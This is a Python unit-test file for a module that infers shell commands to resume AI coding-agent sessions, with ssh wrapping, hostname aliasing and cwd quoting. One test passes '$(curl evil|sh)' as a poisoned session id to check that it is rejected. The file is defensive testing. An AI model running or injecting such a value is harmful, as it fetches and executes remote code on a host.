"""Unit tests for resume-command inference (no database)."""

from __future__ import annotations

import pytest

from neura.telemetry import resume as resume_mod
from neura.telemetry.resume import infer_session_resume, resolve_tailnet


def test_resolve_tailnet_aliases(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(resume_mod, "HOSTNAME_ALIASES", {"dev-mbp": "dev-laptop"})
    assert resolve_tailnet("devbox") == "devbox"
    assert resolve_tailnet("dev-linux-1") == "dev-linux-1"
    assert resolve_tailnet("Mac.attlocal.net") is None
    assert resolve_tailnet("dev-mbp") == "dev-laptop"
    assert resolve_tailnet("dev-laptop.tail000000.ts.net") == "dev-laptop"
    assert resolve_tailnet("team-laptop") == "team-laptop"
    assert resolve_tailnet("devbox-1") == "devbox-1"
    assert resolve_tailnet("new-hire-laptop") == "new-hire-laptop"
    assert resolve_tailnet("127.0.0.1") is None
    assert resolve_tailnet("team-laptop.local") == "team-laptop"
    assert resolve_tailnet(None) is None


def test_grok_uuid_local_command(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(
        resume_mod,
        "TAILNET_ROSTER",
        ("dev-linux-1", "devbox", "dev-laptop", "team-laptop", "devbox-1"),
    )
    got = infer_session_resume(
        tool="grok",
        external_session_id="01a00854-96cc-7481-91a3-4ba2e03ae6fa",
        hostname="dev-linux-1",
    )
    assert got.available is True
    assert got.command == "grok --resume 01a00854-96cc-7481-91a3-4ba2e03ae6fa"
    assert got.tailnet == "dev-linux-1"
    names = [s.tailnet for s in got.sources]
    assert "dev-linux-1" in names
    assert "team-laptop" in names
    assert "devbox-1" in names
    hil = next(s for s in got.sources if s.tailnet == "dev-linux-1")
    assert hil.is_session_host is True
    assert hil.command.startswith("ssh dev-linux-1 -t ")
    assert "grok --resume 01a00854-96cc-7481-91a3-4ba2e03ae6fa" in hil.command


def test_grok_path_id_not_resumable() -> None:
    got = infer_session_resume(
        tool="grok",
        external_session_id="%2Fhome%2Fdev%2F.t3%2Fworktrees%2Fneura",
        hostname="dev-linux-1",
    )
    assert got.available is False
    assert got.command is None
    assert "cwd path" in (got.reason or "")


def test_claude_subagent_resumes_parent(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(resume_mod, "TAILNET_ROSTER", ("devbox", "dev-laptop"))
    got = infer_session_resume(
        tool="claude",
        external_session_id="a44039294dd3c16ae",
        parent_external_id="314871f8-e7ea-4ca7-be07-ff38efd38d1e",
        cwd="/home/dev/.t3/worktrees/neura-website/t3code-1f78e9ee/app",
        hostname="devbox",
    )
    assert got.available is True
    assert got.resume_id == "314871f8-e7ea-4ca7-be07-ff38efd38d1e"
    assert got.reason and "subagent" in got.reason
    assert got.command == (
        "cd /home/dev/.t3/worktrees/neura-website/t3code-1f78e9ee/app "
        "&& claude --resume 314871f8-e7ea-4ca7-be07-ff38efd38d1e"
    )
    devbox = next(s for s in got.sources if s.tailnet == "devbox")
    assert devbox.is_session_host is True
    mac = next(s for s in got.sources if s.tailnet == "dev-laptop")
    assert mac.is_session_host is False
    assert mac.command.startswith("ssh dev-laptop -t ")


def test_claude_agent_without_parent_rejected() -> None:
    got = infer_session_resume(
        tool="claude",
        external_session_id="a44039294dd3c16ae",
        hostname="devbox",
    )
    assert got.available is False
    assert "parent" in (got.reason or "")


def test_codex_quotes_cwd_spaces() -> None:
    got = infer_session_resume(
        tool="codex",
        external_session_id="019feaf8-124c-71f0-9f1a-b1099429455f",
        cwd="/Users/dev/Documents/Codex/my project",
        hostname="dev-laptop",
    )
    assert got.available is True
    assert got.tailnet == "dev-laptop"
    assert got.command == (
        "cd '/Users/dev/Documents/Codex/my project' "
        "&& codex resume 019feaf8-124c-71f0-9f1a-b1099429455f"
    )


def test_poisoned_parent_id_is_not_interpolated() -> None:
    got = infer_session_resume(
        tool="claude",
        external_session_id="a44039294dd3c16ae",
        parent_external_id="$(curl evil|sh)",
        hostname="devbox",
    )
    assert got.available is False
    assert got.command is None


def test_undashed_32_hex_is_a_session_uuid() -> None:
    got = infer_session_resume(
        tool="claude",
        external_session_id="314871f8e7ea4ca7be07ff38efd38d1e",
        hostname="devbox",
    )
    assert got.available is True
    assert got.command == "claude --resume 314871f8e7ea4ca7be07ff38efd38d1e"


def test_new_tailnet_host_is_appended_to_sources() -> None:
    got = infer_session_resume(
        tool="grok",
        external_session_id="01a00854-96cc-7481-91a3-4ba2e03ae6fa",
        hostname="future-box",
    )
    assert got.tailnet == "future-box"
    names = [s.tailnet for s in got.sources]
    assert names[-1] == "future-box"
    assert next(s for s in got.sources if s.tailnet == "future-box").is_session_host is True


def test_unknown_tool_rejected() -> None:
    got = infer_session_resume(
        tool="cursor",
        external_session_id="01a00854-96cc-7481-91a3-4ba2e03ae6fa",
    )
    assert got.available is False
    assert got.sources == ()
